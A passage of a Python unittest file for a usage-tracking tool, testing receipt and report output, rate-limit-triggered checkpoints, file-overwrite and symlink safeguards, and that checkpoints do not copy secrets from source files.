        before = {x.name for x in self.proj.iterdir()}
        code, out, _ = run("receipt", *p)
        self.assertEqual(code, 0)
        self.assertEqual({x.name for x in self.proj.iterdir()}, before)  # printing wrote nothing
        run("report", *p)
        self.assertEqual({x.name for x in self.proj.iterdir()}, before)
        target = self.root / "r.md"
        self.assertEqual(run("receipt", "--output", str(target), "--svg", str(self.root / "r.svg"), *p)[0], 0)
        self.assertTrue(target.exists() and (self.root / "r.svg").exists())
        self.assertEqual(run("receipt", "--output", str(target), *p)[0], 1)  # no silent overwrite
        if POSIX:
            link = self.root / "lnk.md"
            os.symlink(target, link)
            self.assertEqual(run("receipt", "--output", str(link), "--force", *p)[0], 1)

    def test_cli_json(self):
        self.build()
        code, out, _ = run("receipt", "--format", "json", "--path", str(self.proj))
        self.assertEqual(json.loads(out)["scope"], "mission")

    def test_report_without_mission_says_so(self):
        code, out, _ = run("report", "--path", str(self.proj))
        self.assertIn("No mission", out)
        self.assertIn("none (all recorded events)", out)

    def test_no_baseline_means_no_savings_claim(self):
        self.build()
        md = receipt.to_markdown(receipt.collect(self.proj, mission.latest_finished(self.proj)))
        self.assertNotRegex(md.lower(), r"saved \d|\d+% (fewer|less)|savings of")


class RecoveryTests(V3Case):
    def meas(self, five=None, seven=None, t=NOW, reset=NOW + 3600):
        p = status_payload()
        p["rate_limits"] = {}
        if five is not None:
            p["rate_limits"]["five_hour"] = {"used_percentage": five, "resets_at": reset}
        if seven is not None:
            p["rate_limits"]["seven_day"] = {"used_percentage": seven, "resets_at": reset + 86400}
        return usage.parse_statusline(p, t)

    def cps(self):
        d = self.proj / ".last7/checkpoints"
        return list(d.glob("*.json")) if d.is_dir() else []

    def test_below_threshold_nothing(self):
        self.assertIsNone(guard.maybe_checkpoint(self.proj, self.meas(five=50), 90, NOW))
        self.assertEqual(self.cps(), [])

    def test_failed_automatic_write_can_retry_same_window(self):
        with mock.patch("last7.checkpoint.create", side_effect=OSError("test write failure")):
            with self.assertRaises(OSError):
                guard.maybe_checkpoint(self.proj, self.meas(five=91), 90, NOW)
        self.assertFalse((self.proj / ".last7" / "autockpt.json").exists())
        self.assertIsNotNone(guard.maybe_checkpoint(self.proj, self.meas(five=91), 90, NOW))
        self.assertEqual(len(self.cps()), 1)

    def test_crossing_creates_exactly_one(self):
        self.assertIsNotNone(guard.maybe_checkpoint(self.proj, self.meas(five=91), 90, NOW))
        self.assertIsNone(guard.maybe_checkpoint(self.proj, self.meas(five=95), 90, NOW + 5))
        self.assertIsNone(guard.maybe_checkpoint(self.proj, self.meas(five=99), 90, NOW + 5000))
        self.assertEqual(len(self.cps()), 1)
        cp = json.loads(self.cps()[0].read_text())
        self.assertIn("91%", cp["goal"])

    def test_cooldown_between_windows(self):
        guard.maybe_checkpoint(self.proj, self.meas(five=91), 90, NOW)
        self.assertIsNone(guard.maybe_checkpoint(self.proj, self.meas(seven=95, t=NOW + 60), 90, NOW + 60))
        self.assertIsNotNone(guard.maybe_checkpoint(self.proj, self.meas(seven=95, t=NOW + 4000), 90, NOW + 4000))
        self.assertEqual(len(self.cps()), 2)

    def test_stale_or_absent_reading_never_triggers(self):
        self.assertIsNone(guard.maybe_checkpoint(self.proj, self.meas(five=99, t=NOW - 5000), 90, NOW))
        self.assertIsNone(guard.maybe_checkpoint(self.proj, self.meas(five=99, reset=NOW - 1), 90, NOW))
        self.assertIsNone(guard.maybe_checkpoint(self.proj, self.meas(), 90, NOW))
        self.assertEqual(self.cps(), [])

    def test_disabled_by_default_via_statusline(self):
        raw = json.dumps(status_payload(workspace={"project_dir": str(self.proj)}))
        raw = raw.replace('"used_percentage": 23.5', '"used_percentage": 99')
        guard.handle_statusline(raw, None, now=NOW)
        self.assertEqual(self.cps(), [])
        guard.handle_statusline(raw, 90.0, now=NOW)
        self.assertEqual(len(self.cps()), 1)

    def test_checkpoint_holds_no_source(self):
        (self.proj / "app.py").write_text("PASSWORD = 'hunter2hunter2'\n")
        guard.maybe_checkpoint(self.proj, self.meas(five=95), 90, NOW)
        self.assertNotIn("hunter2", self.cps()[0].read_text())
        self.assertEqual((self.proj / "app.py").read_text(), "PASSWORD = 'hunter2hunter2'\n")


class BenchTests(unittest.TestCase):
    def test_bench_runs_and_labels_synthetic(self):
        saved = os.environ.get("LAST7_HOME")
        try:
            r = bench.run(30)
        finally:
            if saved is None:
                os.environ.pop("LAST7_HOME", None)
        self.assertTrue(r["synthetic"])
        text = bench.render(r)
        self.assertIn("SYNTHETIC", text)
        self.assertIn("No claim about tokens or cost saved", text)
        self.assertEqual(r["detector"]["false_positive_fixtures"], 0)
        self.assertEqual(r["runtime"]["storage"]["events_retained"], r["runtime"]["storage"]["events_sent"])

    def test_trust_roundtrip(self):
        with mock.patch.dict(os.environ, {"LAST7_HOME": tempfile_dir()}):
            s = trust.sign({"a": 1})
            self.assertTrue(trust.verify({"a": 1}, s))
            self.assertFalse(trust.verify({"a": 2}, s))
            self.assertFalse(trust.verify({"a": 1}, None))


def tempfile_dir():
    import tempfile
    d = tempfile.mkdtemp()
    return d


if __name__ == "__main__":
    unittest.main()
